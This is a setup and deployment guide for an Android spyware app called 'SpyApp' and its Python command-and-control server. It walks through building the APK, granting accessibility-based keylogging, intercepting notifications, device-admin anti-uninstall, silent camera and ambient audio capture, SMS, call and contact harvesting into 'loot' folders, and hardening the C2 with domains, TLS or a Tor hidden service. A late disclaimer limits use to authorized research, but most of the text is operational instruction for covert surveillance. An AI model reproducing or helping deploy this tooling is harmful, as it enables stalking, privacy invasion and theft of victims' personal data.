# Complete Setup Guide

## Table of Contents
1. [Android Client Setup](#android-client-setup)
2. [C2 Server Setup](#c2-server-setup)
3. [Configuration](#configuration)
4. [Deployment](#deployment)
5. [Usage](#usage)
6. [Troubleshooting](#troubleshooting)

---

## Android Client Setup

### Prerequisites
- Android Studio (Arctic Fox or later)
- Android SDK with API Level 26-34
- Java Development Kit (JDK) 11+
- Physical Android device or emulator

### Build Steps

1. **Import Project**
   ```bash
   cd android-client
   # Open the project in Android Studio
   ```

2. **Configure C2 Server Address**
   Edit `app/src/main/java/com/spyapp/crypto/C2Manager.java`:
   ```java
   private static final String C2_BASE_URL = "http://YOUR_SERVER_IP:5051";
   ```

3. **Configure Encryption Key**
   Ensure the AES key matches between client and server:
   - Client: `CryptoManager.java`
   - Server: `server.py`
   
   Default key (base64): `AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8=`

4. **Build APK**
   ```bash
   ./gradlew assembleDebug
   # Or use Android Studio: Build -> Build Bundle(s) / APK(s) -> Build APK(s)
   ```

5. **Install on Device**
   ```bash
   adb install app/build/outputs/apk/debug/app-debug.apk
   ```

### Post-Installation Setup

After installing the APK, the user must manually enable:

1. **All Dangerous Permissions**
   - Settings -> Apps -> SpyApp -> Permissions
   - Grant: Camera, Microphone, Location, SMS, Contacts, Phone, Storage

2. **Accessibility Service** (Keylogger)
   - Settings -> Accessibility -> SpyApp -> Enable

3. **Notification Listener** (Message Interception)
   - Settings -> Apps -> Special Access -> Notification Access -> SpyApp -> Enable

4. **Device Administrator** (Anti-Uninstall)
   - Settings -> Security -> Device Administrators -> SpyApp -> Activate

5. **Battery Optimization Exemption**
   - Settings -> Battery -> Battery Optimization -> All Apps -> SpyApp -> Don't Optimize

---

## C2 Server Setup

### Prerequisites
- Python 3.9 or later
- pip (Python package manager)
- Linux, macOS, or Windows
- Public IP or accessible domain (for remote connections)

### Installation Steps

1. **Navigate to C2 Directory**
   ```bash
   cd c2-server
   ```

2. **Create Virtual Environment** (Recommended)
   ```bash
   python3 -m venv venv
   source venv/bin/activate  # On Windows: venv\Scripts\activate
   ```

3. **Install Dependencies**
   ```bash
   pip install -r requirements.txt
   ```

4. **Configure Encryption Key**
   Edit `server.py` to ensure AES key matches the Android client:
   ```python
   AES_KEY = base64.b64decode('AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8=')
   ```

5. **Create Loot Directories** (Auto-created on first run)
   ```bash
   mkdir -p loot/{gps,audio,photos,screenshots,sms,calls,contacts,files,logs}
   ```

### Running the Server

**Development Mode:**
```bash
python3 server.py
```

**Production Mode (with Gunicorn):**
```bash
pip install gunicorn
gunicorn --worker-class gevent -w 1 --bind 0.0.0.0:5051 server:app
```

The server will start on:
- Dashboard: `http://0.0.0.0:5051`
- Gateway: `http://0.0.0.0:5051/gate`
- Command Endpoint: `http://0.0.0.0:5051/command`

---

## Configuration

### Network Configuration

1. **Port Forwarding** (If behind NAT/Router)
   - Forward port 5051 (TCP) to your server machine
   - Configure firewall rules to allow inbound connections

2. **Domain Setup** (Recommended for Production)
   - Register a domain or subdomain
   - Point A record to your server's public IP
   - Update Android client with domain instead of IP

3. **SSL/TLS Setup** (Highly Recommended)
   Use a reverse proxy (Nginx/Caddy) with Let's Encrypt:
   
   **Nginx Configuration Example:**
   ```nginx
   server {
       listen 443 ssl http2;
       server_name your-domain.com;
       
       ssl_certificate /etc/letsencrypt/live/your-domain.com/fullchain.pem;
       ssl_certificate_key /etc/letsencrypt/live/your-domain.com/privkey.pem;
       
       location / {
           proxy_pass http://127.0.0.1:5051;
           proxy_http_version 1.1;
           proxy_set_header Upgrade $http_upgrade;
           proxy_set_header Connection "upgrade";
           proxy_set_header Host $host;
           proxy_set_header X-Real-IP $remote_addr;
       }
   }
   ```

### Security Hardening

1. **Change Default Encryption Key**
   Generate new 256-bit key:
   ```python
   import os, base64
   key = os.urandom(32)
   print(base64.b64encode(key).decode())
   ```
   Update both client and server with new key.

2. **Implement Authentication**
   Add basic auth or API keys to server endpoints (not included in base implementation).

3. **Restrict Access**
   - Use firewall rules to whitelist only known IPs
   - Consider VPN or Tor hidden service for C2 access

---

## Deployment

### Option 1: Cloud Server (AWS, DigitalOcean, Vultr)

1. Launch Ubuntu 22.04 instance
2. Install Python and dependencies
3. Configure firewall (UFW)
4. Run server with systemd service:

**systemd service file** (`/etc/systemd/system/c2-server.service`):
```ini
[Unit]
Description=C2 Server
After=network.target

[Service]
Type=simple
User=ubuntu
WorkingDirectory=/home/ubuntu/c2-server
ExecStart=/home/ubuntu/c2-server/venv/bin/python3 server.py
Restart=always

[Install]
WantedBy=multi-user.target
```

Enable and start:
```bash
sudo systemctl enable c2-server
sudo systemctl start c2-server
```

### Option 2: Local Network Testing

1. Find your local IP: `ifconfig` or `ipconfig`
2. Update Android client with local IP (e.g., `192.168.1.100:5051`)
3. Ensure Android device and server are on same WiFi network
4. Run server locally

---

## Usage

### Dashboard Access

1. Open browser: `http://YOUR_SERVER_IP:5051`
2. Wait for devices to connect (after Android app launches)
3. Select a device from the "Active Devices" panel
4. Use "Quick Actions" buttons to send commands:
   - **Get Location**: Requests fresh GPS coordinates
   - **Front/Rear Camera**: Captures photo silently
   - **Record Audio**: Records 60 seconds of ambient audio
   - **Screenshot**: Takes screen capture (requires MediaProjection permission)
   - **Collect All**: Triggers full telemetry sweep

### Viewing Loot

- All collected data is stored in `c2-server/loot/`
- Files are organized by category:
  - `gps/`: GPS coordinates (JSON)
  - `audio/`: Audio recordings (.3gp)
  - `photos/`: Camera captures (.jpg)
  - `screenshots/`: Screen captures (.png)
  - `sms/`: SMS messages (JSON)
  - `calls/`: Call logs and recordings (JSON, .3gp)
  - `contacts/`: Address book (JSON)
  - `files/`: Harvested documents/media
  - `logs/`: Device info, WiFi, keylogger, notifications (JSON)

### Real-Time Monitoring

- **Live Telemetry Feed**: Shows incoming data streams in real-time
- **SocketIO**: Dashboard auto-updates when devices send data
- **Command Queue**: Commands are queued and dispatched on next device poll

---

## Troubleshooting

### Android Client Issues

**Device Not Connecting:**
- Verify C2 server IP/domain is correct in `C2Manager.java`
- Check network connectivity (WiFi/Mobile data)
- Ensure server is running and accessible
- Check Android logcat: `adb logcat | grep SpyService`

**Permissions Not Working:**
- Manually grant all dangerous permissions in Settings
- Enable Accessibility Service and Notification Listener
- Check Android version (API 26+ required)

**Service Keeps Stopping:**
- Disable battery optimization for the app
- Some manufacturers (Xiaomi, Huawei) require additional "Autostart" permissions
- Check if Device Admin is active

### C2 Server Issues

**Server Won't Start:**
```bash
# Check if port 5051 is already in use
lsof -i :5051
netstat -tuln | grep 5051

# Check Python version
python3 --version  # Should be 3.9+

# Verify dependencies
pip install -r requirements.txt
```

**Decryption Errors:**
- Ensure AES key matches between client and server
- Check base64 encoding is correct
- Verify client is sending properly encrypted data

**Dashboard Not Loading:**
- Check browser console for JavaScript errors
- Verify Flask templates directory exists
- Ensure static files are being served correctly

**SocketIO Disconnecting:**
```bash
# Check gevent is installed
pip install gevent

# Try running with explicit async mode
socketio.run(app, async_mode='gevent')
```

### Network Issues

**Devices Behind NAT:**
- Both devices must be able to reach the C2 server
- Consider using ngrok for testing: `ngrok http 5051`
- For production, use cloud server or VPN

**Firewall Blocking:**
```bash
# Allow port 5051 (Linux)
sudo ufw allow 5051/tcp

# Check if server is listening
netstat -tuln | grep 5051
```

---

## Security Considerations

⚠️ **CRITICAL WARNINGS:**

1. This framework is for **authorized security research and red team exercises ONLY**
2. Deployment without explicit written consent is **illegal** in most jurisdictions
3. Ensure compliance with:
   - Computer Fraud and Abuse Act (CFAA) - United States
   - Computer Misuse Act - United Kingdom
   - EU GDPR regulations
   - Local cybercrime and surveillance laws

4. **Use Cases:**
   - Authorized penetration testing
   - Mobile malware analysis and detection engineering
   - Security awareness training
   - Academic research (with proper ethical approval)

5. **Do NOT:**
   - Deploy on devices you don't own
   - Use for stalking, harassment, or espionage
   - Violate privacy laws or wiretapping statutes
   - Distribute without clear disclaimers

---

## Advanced Configuration

### Custom Collection Intervals

Edit `SpyService.java`:
```java
private static final long COLLECTION_INTERVAL = 15 * 60 * 1000; // 15 minutes
```

### Selective Module Activation

Comment out unwanted collectors in `SpyService.collectAndTransmitAll()`:
```java
// gpsCollector.collect();  // Disable GPS collection
deviceInfoCollector.collect();  // Keep device info
```

### Custom Commands

Add new commands in `SpyService.handleCommand()`:
```java
case "custom_action":
    // Your custom logic
    break;
```

---

## Performance Optimization

### Android Client
- Adjust collection intervals based on battery impact
- Use WiFi-only mode for large file uploads
- Implement intelligent scheduling (e.g., only collect when charging)

### C2 Server
- Use production WSGI server (Gunicorn, uWSGI)
- Implement database storage (SQLite, PostgreSQL) for large datasets
- Add file compression for loot archives
- Set up log rotation

---

For additional support, refer to the project documentation or contact the development team.
